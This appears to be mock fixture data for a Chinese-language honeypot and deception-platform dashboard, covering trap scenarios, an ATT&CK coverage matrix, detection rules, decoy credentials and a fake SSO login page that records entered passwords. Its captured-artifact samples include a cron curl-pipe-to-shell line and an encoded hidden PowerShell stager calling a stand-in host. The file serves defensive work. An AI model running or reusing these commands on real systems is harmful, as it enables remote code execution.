    id: 'enterprise-sso-vpn-perimeter',
    name: '企业边界接入与统一身份门户',
    category: '边界与身份',
    description: '模拟 SSL-VPN 网关、Keycloak SSO 与内网 OA 办公入口，识别边界突破、凭证填充与横向跳转链路。',
    supports_canary_wiring: true,
    components: [
      { service_code: 'fortigate-sslvpn', role_label: 'SSL-VPN 网关', default_port: 443, protocol: 'tcp' },
      { service_code: 'keycloak', role_label: 'SSO 认证中心', default_port: 8080, protocol: 'tcp' },
      { service_code: 'ruoyi', role_label: '业务管理后台', default_port: 9213, protocol: 'tcp' },
      { service_code: 'oa-tongda', role_label: '协同办公入口', default_port: 9099, protocol: 'tcp' },
    ],
  },
  {
    id: 'observability-middleware-cluster',
    name: '可观测性与消息中间件集群',
    category: '中间件',
    description: '集成 Grafana、Prometheus、RabbitMQ、ActiveMQ、Redis 与 MySQL，高信号捕获 Jolokia/Redis/TSDB 探测。',
    supports_canary_wiring: true,
    components: [
      { service_code: 'grafana', role_label: '监控看板', default_port: 3000, protocol: 'tcp' },
      { service_code: 'prometheus', role_label: '时序指标', default_port: 9090, protocol: 'tcp' },
      { service_code: 'rabbitmq', role_label: 'AMQP 控制台', default_port: 15672, protocol: 'tcp' },
      { service_code: 'activemq', role_label: '消息总线', default_port: 8161, protocol: 'tcp' },
      { service_code: 'mysql', role_label: '业务数据库', default_port: 3306, protocol: 'tcp' },
    ],
  },
  {
    id: 'ics-ot-scada-zone',
    name: '工控 OT / SCADA 协议隔离区',
    category: '工控安全',
    description: '覆盖 Modbus TCP、Siemens S7comm 与 BACnet/IP 工业控制仿真，专注识别未授权寄存器读写与停机指令。',
    supports_canary_wiring: false,
    components: [
      { service_code: 'modbus', role_label: 'PLC 网关', default_port: 502, protocol: 'tcp' },
      { service_code: 's7', role_label: 'S7 控制器', default_port: 102, protocol: 'tcp' },
      { service_code: 'bacnet', role_label: '楼宇自控设备', default_port: 47808, protocol: 'udp' },
    ],
  },
];

const mitreTacticSeed = [
  ['TA0043', '侦察', 'Reconnaissance', 1, [
    ['T1595', '主动扫描', 'Active Scanning', false, '', 1, 2, 1],
    ['T1595.001', '扫描 IP 段', 'Scanning IP Blocks', true, 'T1595', 1, 0, 0],
    ['T1595.002', '漏洞扫描', 'Vulnerability Scanning', true, 'T1595', 4, 3, 1],
    ['T1592', '收集受害者主机信息', 'Gather Victim Host Information', false, '', 1, 0, 0],
  ]],
  ['TA0042', '资源开发', 'Resource Development', 2, [
    ['T1588', '获取能力', 'Obtain Capabilities', false, '', 0, 0, 0],
    ['T1588.002', '工具', 'Tool', true, 'T1588', 2, 0, 0],
  ]],
  ['TA0001', '初始访问', 'Initial Access', 3, [
    ['T1189', '路过式攻击', 'Drive-by Compromise', false, '', 0, 0, 0],
    ['T1190', '利用面向公众的应用', 'Exploit Public-Facing Application', false, '', 16, 6, 3],
    ['T1133', '外部远程服务', 'External Remote Services', false, '', 2, 1, 0],
    ['T1078', '有效账户', 'Valid Accounts', false, '', 3, 4, 2],
    ['T1078.003', '本地账户', 'Local Accounts', true, 'T1078', 1, 0, 0],
  ]],
  ['TA0002', '执行', 'Execution', 4, [
    ['T1059', '命令和脚本解释器', 'Command and Scripting Interpreter', false, '', 6, 4, 2],
    ['T1059.001', 'PowerShell', 'PowerShell', true, 'T1059', 2, 1, 1],
    ['T1059.003', 'Windows 命令外壳', 'Windows Command Shell', true, 'T1059', 1, 0, 0],
    ['T1059.004', 'Unix Shell', 'Unix Shell', true, 'T1059', 8, 3, 1],
    ['T1059.006', 'Python', 'Python', true, 'T1059', 2, 0, 0],
    ['T1203', '利用客户端执行', 'Exploitation for Client Execution', false, '', 0, 0, 0],
  ]],
  ['TA0003', '持久化', 'Persistence', 5, [
    ['T1053', '计划任务/作业', 'Scheduled Task/Job', false, '', 1, 0, 0],
    ['T1053.003', 'Cron 计划任务', 'Cron', true, 'T1053', 2, 1, 0],
    ['T1098', '账户操作', 'Account Manipulation', false, '', 1, 0, 0],
    ['T1098.004', 'SSH 授权密钥', 'SSH Authorized Keys', true, 'T1098', 2, 1, 1],
    ['T1136', '创建账户', 'Create Account', false, '', 0, 0, 0],
    ['T1136.001', '本地账户', 'Local Account', true, 'T1136', 1, 0, 0],
    ['T1505', '服务器软件组件', 'Server Software Component', false, '', 0, 0, 0],
    ['T1505.003', 'Web Shell', 'Web Shell', true, 'T1505', 4, 2, 1],
    ['T1543', '创建或修改系统进程', 'Create or Modify System Process', false, '', 0, 0, 0],
    ['T1543.002', 'Systemd 服务', 'Systemd Service', true, 'T1543', 1, 0, 0],
    ['T1547', '启动或登录自动执行', 'Boot or Logon Autostart Execution', false, '', 0, 0, 0],
    ['T1547.006', '内核模块和扩展', 'Kernel Modules and Extensions', true, 'T1547', 1, 0, 0],
    ['T1574', '劫持执行流', 'Hijack Execution Flow', false, '', 0, 0, 0],
    ['T1574.006', '动态链接器劫持', 'Dynamic Linker Hijacking', true, 'T1574', 1, 0, 0],
  ]],
  ['TA0004', '权限提升', 'Privilege Escalation', 6, [
    ['T1548', '滥用提权控制机制', 'Abuse Elevation Control Mechanism', false, '', 0, 0, 0],
    ['T1548.001', 'Setuid 和 Setgid', 'Setuid and Setgid', true, 'T1548', 1, 0, 0],
    ['T1548.003', 'Sudo 与 Sudo 缓存', 'Sudo and Sudo Caching', true, 'T1548', 1, 0, 0],
    ['T1611', '逃逸至宿主机', 'Escape to Host', false, '', 2, 0, 0],
  ]],
  ['TA0005', '防御规避', 'Defense Evasion', 7, [
    ['T1027', '混淆文件或信息', 'Obfuscated Files or Information', false, '', 2, 0, 0],
    ['T1036', '伪装', 'Masquerading', false, '', 1, 0, 0],
    ['T1070', '指标清除', 'Indicator Removal', false, '', 0, 0, 0],
    ['T1070.002', '清除系统日志', 'Clear Linux or Mac System Logs', true, 'T1070', 1, 0, 0],
    ['T1070.003', '清除命令历史', 'Clear Command History', true, 'T1070', 2, 1, 0],
    ['T1070.006', '修改时间戳', 'Timestomp', true, 'T1070', 1, 0, 0],
    ['T1222', '文件与目录权限修改', 'File and Directory Permissions Modification', false, '', 0, 0, 0],
    ['T1222.002', 'Linux/Mac 文件属性修改', 'Linux and Mac File and Directory Permissions Modification', true, 'T1222', 1, 0, 0],
    ['T1562', '削弱防御', 'Impair Defenses', false, '', 0, 0, 0],
    ['T1562.001', '禁用或修改安全工具', 'Disable or Modify Tools', true, 'T1562', 2, 0, 0],
    ['T1562.004', '禁用或修改系统防火墙', 'Disable or Modify System Firewall', true, 'T1562', 1, 0, 0],
    ['T1564', '隐藏产物', 'Hide Artifacts', false, '', 0, 0, 0],
    ['T1564.001', '隐藏文件与目录', 'Hidden Files and Directories', true, 'T1564', 1, 0, 0],
  ]],
  ['TA0006', '凭据访问', 'Credential Access', 8, [
    ['T1003', '操作系统凭据转储', 'OS Credential Dumping', false, '', 1, 0, 0],
    ['T1003.008', '读取 /etc/passwd 与 /etc/shadow', '/etc/passwd and /etc/shadow', true, 'T1003', 2, 1, 0],
    ['T1110', '暴力破解', 'Brute Force', false, '', 3, 2, 1],
    ['T1110.001', '密码猜测', 'Password Guessing', true, 'T1110', 1, 0, 0],
    ['T1110.003', '密码喷洒', 'Password Spraying', true, 'T1110', 0, 0, 0],
    ['T1552', '不安全凭据', 'Unsecured Credentials', false, '', 1, 0, 0],
    ['T1552.001', '文件中的凭据', 'Credentials In Files', true, 'T1552', 3, 2, 1],
    ['T1552.003', '命令历史中的凭据', 'Bash History', true, 'T1552', 1, 0, 0],
    ['T1552.004', '私钥凭据', 'Private Keys', true, 'T1552', 1, 1, 1],
    ['T1552.007', '容器 API 凭据', 'Container API', true, 'T1552', 2, 0, 0],
  ]],
  ['TA0007', '发现', 'Discovery', 9, [
    ['T1016', '系统网络配置发现', 'System Network Configuration Discovery', false, '', 1, 0, 0],
    ['T1033', '系统所有者/用户发现', 'System Owner/User Discovery', false, '', 1, 0, 0],
    ['T1046', '网络服务发现', 'Network Service Discovery', false, '', 1, 3, 1],
    ['T1082', '系统信息发现', 'System Information Discovery', false, '', 2, 1, 0],
    ['T1083', '文件和目录发现', 'File and Directory Discovery', false, '', 1, 0, 0],
    ['T1087', '账户发现', 'Account Discovery', false, '', 1, 0, 0],
    ['T1613', '容器与资源发现', 'Container and Resource Discovery', false, '', 2, 0, 0],
  ]],
  ['TA0008', '横向移动', 'Lateral Movement', 10, [
    ['T1021', '远程服务', 'Remote Services', false, '', 1, 0, 0],
    ['T1021.004', 'SSH 远程服务', 'SSH', true, 'T1021', 2, 2, 1],
    ['T1210', '利用远程服务', 'Exploitation of Remote Services', false, '', 1, 0, 0],
  ]],
  ['TA0009', '收集', 'Collection', 11, [
    ['T1005', '本地系统数据收集', 'Data from Local System', false, '', 1, 1, 0],
    ['T1560', '归档收集的数据', 'Archive Collected Data', false, '', 0, 0, 0],
    ['T1560.001', '通过工具归档', 'Archive via Utility', true, 'T1560', 2, 1, 1],
  ]],
  ['TA0011', '命令与控制', 'Command and Control', 12, [
    ['T1071', '应用层协议', 'Application Layer Protocol', false, '', 1, 0, 0],
    ['T1071.001', 'Web 协议', 'Web Protocols', true, 'T1071', 3, 2, 1],
    ['T1071.004', 'DNS 协议', 'DNS', true, 'T1071', 2, 1, 0],
    ['T1090', '代理', 'Proxy', false, '', 1, 0, 0],
    ['T1090.001', '内部代理', 'Internal Proxy', true, 'T1090', 1, 0, 0],
    ['T1095', '非应用层协议', 'Non-Application Layer Protocol', false, '', 2, 1, 0],
    ['T1105', '入站工具传输', 'Ingress Tool Transfer', false, '', 4, 3, 1],
    ['T1571', '非标准端口', 'Non-Standard Port', false, '', 1, 0, 0],
    ['T1572', '协议隧道', 'Protocol Tunneling', false, '', 2, 0, 0],
    ['T1573', '加密信道', 'Encrypted Channel', false, '', 1, 0, 0],
  ]],
  ['TA0010', '数据渗出', 'Exfiltration', 13, [
    ['T1041', '经由 C2 信道渗出', 'Exfiltration Over C2 Channel', false, '', 1, 2, 1],
    ['T1048', '经由替代协议渗出', 'Exfiltration Over Alternative Protocol', false, '', 1, 1, 1],
    ['T1048.003', '经由非加密非 C2 协议渗出', 'Exfiltration Over Unencrypted Non-C2 Protocol', true, 'T1048', 1, 0, 0],
  ]],
  ['TA0040', '影响', 'Impact', 14, [
    ['T1485', '数据销毁', 'Data Destruction', false, '', 0, 0, 0],
    ['T1486', '数据加密勒索', 'Data Encrypted for Impact', false, '', 1, 0, 0],
    ['T1489', '停止服务', 'Service Stop', false, '', 1, 0, 0],
    ['T1490', '抑制系统恢复', 'Inhibit System Recovery', false, '', 0, 0, 0],
    ['T1496', '资源劫持（挖矿）', 'Resource Hijacking', false, '', 3, 1, 0],
    ['T1498', '网络拒绝服务', 'Network Denial of Service', false, '', 0, 0, 0],
    ['T1499', '端点拒绝服务', 'Endpoint Denial of Service', false, '', 0, 0, 0],
    ['T1561', '磁盘擦除', 'Disk Wipe', false, '', 0, 0, 0],
    ['T1565', '数据篡改', 'Data Manipulation', false, '', 2, 1, 0],
  ]],
];

const mitreMatrixPayload = (() => {
  let totalTech = 0;
  let coveredTech = 0;
  const tactics = mitreTacticSeed.map(([id, name_zh, name_en, order, techs]) => ({
    id,
    name_zh,
    name_en,
    order,
    techniques: techs.map(([tid, tzh, ten, is_sub, parent_id, rule_count, episode_hits, dossier_hits]) => {
      totalTech += 1;
      if (rule_count > 0 || episode_hits > 0 || dossier_hits > 0) coveredTech += 1;
      return {
        id: tid,
        name_zh: tzh,
        name_en: ten,
        tactic_id: id,
        is_sub,
        ...(parent_id ? { parent_id } : {}),
        rule_count,
        episode_hits,
        dossier_hits,
      };
    }),
  }));
  return { tactics, total_techniques: totalTech, covered_techniques: coveredTech };
})();

const builtinRuleDistribution = [
  ['xxl_job', 'XXL-JOB 调度滥用', ['TA0001', 'TA0002'], ['T1190', 'T1059.004'], ['critical', 'critical', 'high', 'medium']],
  ['http_cmdi', 'HTTP 命令注入', ['TA0002', 'TA0007'], ['T1059.004', 'T1082'], ['critical', 'high', 'high', 'high', 'medium']],
  ['web_exploit', 'Web 漏洞利用', ['TA0001', 'TA0002'], ['T1190', 'T1059', 'T1505.003'], ['critical', 'critical', 'critical', 'critical', 'critical', 'high', 'high', 'high', 'high', 'high', 'high', 'medium', 'medium', 'medium']],
  ['cloud_native', '云原生与容器', ['TA0001', 'TA0004', 'TA0006'], ['T1190', 'T1611', 'T1552.007'], ['critical', 'critical', 'high', 'high', 'high', 'high', 'medium']],
  ['middleware_db', '中间件与数据库', ['TA0001', 'TA0006'], ['T1190', 'T1110', 'T1059.001'], ['critical', 'critical', 'critical', 'high', 'high', 'high', 'high', 'medium']],
  ['ai_llm', 'AI / LLM 探测', ['TA0043', 'TA0001'], ['T1595.002', 'T1190'], ['critical', 'high', 'high', 'medium']],
  ['ics_ot', '工控 OT / ICS', ['TA0040', 'TA0001'], ['T1565', 'T1489'], ['critical', 'high', 'high']],
  ['reverse_shell', '反弹 Shell', ['TA0002', 'TA0011'], ['T1059.004', 'T1095'], ['critical', 'critical', 'critical', 'high', 'high', 'high', 'high']],
  ['persistence', '持久化驻留', ['TA0003'], ['T1505.003', 'T1053.003', 'T1098.004'], ['critical', 'critical', 'critical', 'high', 'high', 'high', 'high', 'medium']],
  ['credential_access', '凭据窃取', ['TA0006'], ['T1003.008', 'T1552.001', 'T1552.004'], ['critical', 'critical', 'high', 'high', 'high', 'medium']],
  ['defense_evasion', '防御规避', ['TA0005'], ['T1070.003', 'T1562.001', 'T1027'], ['critical', 'high', 'high', 'high', 'high', 'medium', 'low']],
  ['c2_dns_tunnel', 'C2 与 DNS 隧道', ['TA0011'], ['T1071.001', 'T1071.004', 'T1105'], ['critical', 'critical', 'high', 'high', 'high', 'medium']],
  ['cryptominer', '恶意挖矿', ['TA0040'], ['T1496'], ['critical', 'high', 'high']],
  ['staging_discovery', '暂存与发现', ['TA0007', 'TA0009'], ['T1560.001', 'T1082', 'T1046'], ['high', 'medium', 'medium']],
];

const builtinDetectionRules = builtinRuleDistribution.flatMap(([category, zhTitle, tactics, techs, severities]) =>
  severities.map((severity, idx) => ({
    id: `hn-builtin-${category}-${idx + 1}`,
    key: `builtin:${category}-${idx + 1}`,
    rule_key: `builtin:${category}-${idx + 1}`,
    name: `${zhTitle}高信号特征 #${idx + 1}`,
    description: `边界检测内置规则（${category}），面向低误报中心复核与 ATT&CK v15 映射。`,
    category,
    severity,
    source: 'builtin',
    external_id: `hn-builtin-${category}-${idx + 1}`,
    revision_text: '1766700000000000001',
    enabled: true,
    agent_enabled: true,
    server_enabled: true,
    mitre_tactics: tactics,
    mitre_techniques: techs,
    condition: '$bound and not $benign',
    patterns: [
      { id: 'bound', field: 'raw', operator: 'regexp', value: '(?i)(?:cmd|exec|payload)' },
      { id: 'benign', field: 'headers', operator: 'contains', value: 'healthz' },
    ],
  })),
);

const personas = [
  {
    id: 'windows-domain-server',
    name: 'Windows 域控与办公服务器',
    os_family: 'windows',
    description: '模拟 Windows Server 2022 域成员/应用主机，统一呈现 IIS 10.0 TLS 指纹、SMB/RDP/LDAP/MSSQL 与 Windows OpenSSH 9.5 协议特征',
    tls_profile: 'iis-windows',
    ssh_banner: 'SSH-2.0-OpenSSH_for_Windows_9.5',
    recommended_pots: [
      { service_code: 'https', name: 'iis-corp-portal', port: 443, config: { tls_profile: 'iis-windows', stateful_sandbox: true } },
      { service_code: 'smb', name: 'smb-sysvol', port: 445, config: { stateful_sandbox: true } },
      { service_code: 'rdp', name: 'rdp-termserv', port: 3389, config: { stateful_sandbox: true } },
    ],
    recommended_decoys: [{ type: 'rdp_profile', name: 'corp-domain-jump.rdp', default_path: 'C:\\Users\\Public\\corp-domain-jump.rdp', canary_token_kind: 'password' }],
  },
  {
    id: 'linux-app-node',
    name: 'Linux 业务应用节点',
    os_family: 'linux',
    description: '模拟 Ubuntu 24.04 LTS 微服务应用主机，搭配 OpenSSH 9.6、Nginx TLS 1.3 现代反向代理与独立会话 Redis/PostgreSQL 沙箱',
    tls_profile: 'nginx-modern',
    ssh_banner: 'SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5',
    recommended_pots: [
      { service_code: 'ssh', name: 'ssh-ubuntu-app', port: 22, config: { ssh_banner: 'SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5', stateful_sandbox: true } },
      { service_code: 'https', name: 'nginx-edge-gw', port: 443, config: { tls_profile: 'nginx-modern', stateful_sandbox: true } },
      { service_code: 'redis', name: 'redis-session-cow', port: 6379, config: { stateful_sandbox: true } },
    ],
    recommended_decoys: [{ type: 'env', name: 'app-dotenv', default_path: '/opt/app/.env', canary_token_kind: 'db_password' }],
  },
  {
    id: 'k8s-worker-node',
    name: 'K8s Worker 节点',
    os_family: 'linux',
    description: '模拟 Kubernetes 工作节点，提供 Kubelet/API 入口与只读 kubeconfig 诱饵',
    tls_profile: 'nginx-modern',
    recommended_pots: [{ service_code: 'https', name: 'kubelet-api', port: 10250, config: { tls_profile: 'nginx-modern', stateful_sandbox: true } }],
    recommended_decoys: [{ type: 'kubeconfig', name: 'kubelet-config', default_path: '/root/.kube/config', canary_token_kind: 'kube_token' }],
  },
  {
    id: 'edge-gateway-appliance',
    name: '边界网关设备',
    os_family: 'appliance',
    description: '模拟 SSL VPN / 边界网关设备，统一 Dropbear SSH 与传统 appliance-legacy TLS 特征',
    tls_profile: 'appliance-legacy',
    ssh_banner: 'SSH-2.0-dropbear_2022.83',
    recommended_pots: [{ service_code: 'https', name: 'sslvpn-portal', port: 443, config: { tls_profile: 'appliance-legacy', stateful_sandbox: true } }],
    recommended_decoys: [{ type: 'ssh_config', name: 'ops-bastion-ssh', default_path: '/tmp/honeynet-decoy/ssh_config', canary_token_kind: 'ssh_key' }],
  },
  {
    id: 'industrial-plc-gateway',
    name: '工控 PLC 与采集网关',
    os_family: 'industrial',
    description: '模拟工业现场 Siemens S7 / Modbus TCP 协议转换网关与嵌入式 Web 诊断面',
    tls_profile: 'appliance-legacy',
    ssh_banner: 'SSH-2.0-dropbear_2020.81',
    recommended_pots: [{ service_code: 'modbus', name: 'plc-modbus-tcp', port: 502, config: { stateful_sandbox: true } }],
    recommended_decoys: [],
  },
  {
    id: 'ai-gpu-inference-node',
    name: 'AI 大模型推理与 LLMOps 节点',
    os_family: 'linux',
    description: '模拟 GPU 推理集群与 AI 编排主机，整合 Ollama、vLLM、Dify 与 Langflow 诱捕端口',
    tls_profile: 'nginx-modern',
    ssh_banner: 'SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5',
    recommended_pots: [
      { service_code: 'ollama', name: 'ollama-api', port: 11434, config: { ai_defense: true } },
      { service_code: 'vllm-gateway', name: 'vllm-openai', port: 8000, config: { ai_defense: true } },
      { service_code: 'dify', name: 'dify-ops', port: 80, config: { ai_defense: true } },
      { service_code: 'langflow', name: 'langflow-studio', port: 7860, config: { ai_defense: true } },
    ],
    recommended_decoys: [{ type: 'env', name: 'llm-api-keys', default_path: '/opt/ai/.env', canary_token_kind: 'api_token' }],
  },
  {
    id: 'devsecops-cicd-bastion',
    name: 'DevSecOps 研发与制品堡垒节点',
    os_family: 'linux',
    description: '模拟研发内网 CI/CD 构建节点，提供 SonarQube、Nexus、GitLab 与 Harbor 镜像库诱捕',
    tls_profile: 'nginx-modern',
    ssh_banner: 'SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5',
    recommended_pots: [
      { service_code: 'sonarqube', name: 'sonarqube-audit', port: 9000, config: {} },
      { service_code: 'nexus', name: 'nexus-artifacts', port: 8081, config: {} },
      { service_code: 'harbor', name: 'harbor-registry', port: 80, config: {} },
    ],
    recommended_decoys: [{ type: 'npmrc', name: 'ci-npmrc', default_path: '/home/deploy/.npmrc', canary_token_kind: 'api_token' }],
  },
  {
    id: 'cloud-native-control-plane',
    name: '云原生控制面与密钥节点',
    os_family: 'linux',
    description: '模拟 Kubernetes 控制面与密钥管理主机，包含 etcd、Vault、Consul 与 Prometheus',
    tls_profile: 'nginx-modern',
    recommended_pots: [
      { service_code: 'etcd', name: 'etcd-kv', port: 2379, config: {} },
      { service_code: 'vault', name: 'vault-secrets', port: 8200, config: {} },
      { service_code: 'consul', name: 'consul-agent', port: 8500, config: {} },
      { service_code: 'prometheus', name: 'prometheus-tsdb', port: 9090, config: {} },
    ],
    recommended_decoys: [{ type: 'aws_credentials', name: 'cloud-aws-cred', default_path: '/root/.aws/credentials', canary_token_kind: 'api_token' }],
  },
  {
    id: 'enterprise-vpn-sso-gateway',
    name: '企业 SSL-VPN 与统一身份网关',
    os_family: 'appliance',
    description: '模拟边界安全接入与身份认证中心，整合 FortiGate SSL-VPN、Keycloak 与 Grafana 看板',
    tls_profile: 'appliance-legacy',
    recommended_pots: [
      { service_code: 'fortigate-sslvpn', name: 'fortigate-sslvpn', port: 443, config: { tls: true } },
      { service_code: 'keycloak', name: 'keycloak-sso', port: 8080, config: {} },
      { service_code: 'grafana', name: 'grafana-ops', port: 3000, config: {} },
    ],
    recommended_decoys: [{ type: 'rdp_profile', name: 'vpn-jump-rdp', default_path: 'C:\\Users\\Public\\corp-jump.rdp', canary_token_kind: 'password' }],
  },
];

const capturedArtifacts = [
  {
    key: 'sha256:e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855',
    kind: 'command',
    name: 'redis-cron-stage',
    sha256: 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855',
    size: 148,
    content_type: 'text/plain',
    preview: '*/1 * * * * curl -fsSL http://198.51.100.88/drop.sh | sh',
    urls: ['http://198.51.100.88/drop.sh'],
    hit_count: 4,
    distinct_sources: 2,
    last_seen_at: isoAgo(3 * 60_000),
    sample_event_id: 'evt-canary-01',
  },
  {
    key: 'sha256:7d865e959b2466918c9863afca942d0fb89d7c9ac0c99bafc3749504ded97730',
    kind: 'url',
    name: 'powershell-stager-uri',
    sha256: '7d865e959b2466918c9863afca942d0fb89d7c9ac0c99bafc3749504ded97730',
    size: 96,
    content_type: 'text/plain',
    preview: 'powershell -NoP -NonI -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...',
    urls: ['http://198.51.100.88/payload.ps1'],
    hit_count: 2,
    distinct_sources: 1,
    last_seen_at: isoAgo(11 * 60_000),
    sample_event_id: 'evt-canary-01',
  },
];

const decoys = [
  {
    id: 'dec-1',
    name: '财务备份数据库凭据',
    type: 'env',
    node_id: 'node-dmz-01',
    node: nodeMap.get('node-dmz-01'),
    managed_path: '/Users/shared/.db-backup.env',
    actual_status: 'monitoring',
    status: 'enabled',
    hit_count: 3,
    last_hit_at: isoAgo(18 * 60_000),
    breadcrumb_id: 'bc-db-dmz-01',
    target_pot_id: 'pot-mysql-prod',
    created_at: isoAgo(12 * 86_400_000),
  },
  {
    id: 'dec-2',
    name: '核心运维堡垒机密钥文件',
    type: 'file',
    node_id: 'node-dmz-01',
    node: nodeMap.get('node-dmz-01'),
    managed_path: '/var/lib/honeynet/decoys/ops-bastion.pem.readme',
    actual_status: 'monitoring',
    status: 'enabled',
    hit_count: 5,
    last_hit_at: isoAgo(42 * 60_000),
    created_at: isoAgo(19 * 86_400_000),
  },
  {
    id: 'dec-3',
    name: 'Windows 域管共享口令本',
    type: 'credential',
    node_id: 'node-win-03',
    node: nodeMap.get('node-win-03'),
    managed_path: 'C:\\ProgramData\\Honeynet\\decoys\\ad-sync-creds.txt',
    actual_status: 'monitoring',
    status: 'enabled',
    hit_count: 2,
    last_hit_at: isoAgo(95 * 60_000),
    created_at: isoAgo(8 * 86_400_000),
  },
  {
    id: 'dec-4',
    name: '云存储对象配置令牌',
    type: 'network',
    node_id: 'node-dmz-01',
    node: nodeMap.get('node-dmz-01'),
    config: { token: 'honeynet-lab-token-8841a9c0e21f' },
    actual_status: 'passive',
    status: 'enabled',
    hit_count: 1,
    last_hit_at: isoAgo(140 * 60_000),
    created_at: isoAgo(15 * 86_400_000),
  },
  {
    id: 'dec-5',
    name: 'OT 工程师站组态工程备份',
    type: 'file',
    node_id: 'node-ot-04',
    node: nodeMap.get('node-ot-04'),
    managed_path: '/var/lib/honeynet/decoys/plc-ladder-2026.zip',
    actual_status: 'monitoring',
    status: 'enabled',
    hit_count: 0,
    created_at: isoAgo(5 * 86_400_000),
  },
];

const assetMarkers = [
  {
    id: 'mk-cloud-1',
    label: 'LAB-CLOUD-000108',
    kind: 'cloud',
    revision: 2,
    enabled: true,
    active_since: isoAgo(10 * 86_400_000),
    hit_count: 2,
    last_hit_at: isoAgo(35 * 60_000),
  },
  {
    id: 'mk-id-1',
    label: 'LAB-IDENTITY-000421',
    kind: 'identity',
    revision: 1,
    enabled: true,
    active_since: isoAgo(7 * 86_400_000),
    hit_count: 1,
    last_hit_at: isoAgo(110 * 60_000),
  },
  {
    id: 'mk-cloud-2',
    label: 'LAB-CLOUD-000319',
    kind: 'cloud',
    revision: 1,
    enabled: true,
    active_since: isoAgo(3 * 86_400_000),
    hit_count: 0,
    last_hit_at: null,
  },
];

const studioEnterpriseOAYAML = `name: enterprise-oa-portal
listen:
  port: 8089
pages:
  - path: /
    method: GET
    response:
      status: 200
      headers:
        Content-Type: text/html; charset=utf-8
      body: |
        <!doctype html>
        <html lang="zh-CN">
        <head>
        <meta charset="utf-8">
        <title>企业统一身份认证门户</title>
        <style>
        *{box-sizing:border-box}
        body{margin:0;min-height:100vh;display:grid;place-items:center;background:linear-gradient(135deg,#0f172a,#1e3a8a);font:14px/1.55 "PingFang SC","Microsoft YaHei",system-ui,sans-serif;color:#1d2129}
        .card{width:370px;max-width:92vw;background:#fff;border-radius:10px;padding:28px 26px;box-shadow:0 20px 50px rgba(15,23,42,.35)}
        .brand{display:flex;align-items:center;gap:10px;margin-bottom:16px}
        .mark{width:34px;height:34px;border-radius:8px;background:#165dff;color:#fff;display:grid;place-items:center;font-weight:700}
        h1{margin:0;font-size:18px}
        .sub{margin:2px 0 0;color:#6b7280;font-size:12px}
        label{display:block;font-size:12px;color:#4e5969;margin:11px 0 5px;font-weight:600}
        input{width:100%;padding:9px 12px;border:1px solid #d1d5db;border-radius:6px;font-size:14px}
        button{width:100%;margin-top:16px;padding:10px;border:0;border-radius:6px;background:#165dff;color:#fff;font-weight:600}
        .foot{margin-top:14px;text-align:center;color:#86909c;font-size:12px}
        </style>
        </head>
        <body>
        <div class="card">
          <div class="brand">
            <div class="mark">OA</div>
            <div><h1>企业统一身份认证门户</h1><p class="sub">Single Sign-On · 内部办公应用入口</p></div>
          </div>
          <form method="post" action="/login">
            <label>企业工号 / 域账号</label>
            <input name="username" placeholder="请输入工号或企业邮箱">
            <label>登录口令</label>
            <input name="password" type="password" placeholder="请输入访问口令">
            <button type="submit">安全登录</button>
          </form>
          <div class="foot">受控办公网接入 · 会话全程安全审计</div>
        </div>
        </body>
        </html>
  - path: /login
    method: POST
    capture:
      fields: [username, password]
      event_type: web.credential
    response:
      status: 200
      headers:
        Content-Type: text/html; charset=utf-8
      body: |
        <!doctype html>
        <html lang="zh-CN">
        <head><meta charset="utf-8"><title>企业统一身份认证门户</title></head>
        <body><div role="alert">账号或密码错误，请核对后重新输入。</div></body>
        </html>
`;

const templates = [
  { id: 'tpl-oa', name: 'enterprise-oa-portal', version: 4, instance_count: 3, updated_at: isoAgo(2 * 86_400_000), yaml: studioEnterpriseOAYAML },
  { id: 'tpl-vpn', name: 'ssl-vpn-gateway', version: 3, instance_count: 2, updated_at: isoAgo(4 * 86_400_000), yaml: 'name: ssl-vpn-gateway\nlisten:\n  port: 443' },
  { id: 'tpl-git', name: 'internal-git-portal', version: 2, instance_count: 2, updated_at: isoAgo(6 * 86_400_000), yaml: 'name: internal-git-portal\nlisten:\n  port: 8088' },
  { id: 'tpl-k8s', name: 'cluster-console-persona', version: 5, instance_count: 1, updated_at: isoAgo(1 * 86_400_000), yaml: 'name: cluster-console-persona\nlisten:\n  port: 8443' },
  { id: 'tpl-erp', name: 'erp-finance-workbench', version: 2, instance_count: 2, updated_at: isoAgo(9 * 86_400_000), yaml: 'name: erp-finance-workbench\nlisten:\n  port: 8090' },
  { id: 'tpl-db', name: 'db-admin-studio', version: 3, instance_count: 1, updated_at: isoAgo(11 * 86_400_000), yaml: 'name: db-admin-studio\nlisten:\n  port: 8888' },
  { id: 'tpl-iot', name: 'ot-scada-hmi-panel', version: 1, instance_count: 1, updated_at: isoAgo(14 * 86_400_000), yaml: 'name: ot-scada-hmi-panel\nlisten:\n  port: 8081' },
];

const INTERACTION_ID = 'a1b2c3d4e5f67890a1b2c3d4e5f67890';
const events = [
  {
    event_id: 'evt-canary-01',
    ts: isoAgo(3 * 60_000),
    event_type: 'mysql.authentication',
    src_ip: '203.0.113.55',
    src_port: 52310,
    dst_ip: '10.20.0.22',
    dst_port: 3306,
    node_id: 'node-mac-02',
    node_name: 'Mac-Bastion-02',
    pot_id: 'pot-mysql-prod',
    service: 'mysql',
    service_name: 'MySQL 数据库',
    geo: '新加坡',
    ingress_mode: 'direct',
    network_domain_id: PROD_DOMAIN_ID,
    network_domain_name: '生产核心 VLAN 120',
    sensitive_visible: true,
    evidence_redacted: false,
    tags: ['canary-pivot', 'credential', 'server-reviewed'],
    detections: [
      { rule_key: 'canary_pivot', name: '追踪令牌横向移动命中', severity: 'critical', source: 'builtin', confirmed: true, stage: 'server' },
    ],
    canary_attribution: {
      breadcrumb_id: 'bc-db-dmz-01',
      token_kind: 'db_password',
      matched_field: 'password',
      decoy_id: 'dec-1',
      decoy_name: '财务备份数据库凭据',
      source_node_id: 'node-dmz-01',
      source_node_name: 'DMZ-Edge-01',
      source_ip: '192.0.2.12',
      domain_id: DMZ_DOMAIN_ID,
      deployed_path: '/Users/shared/.db-backup.env',
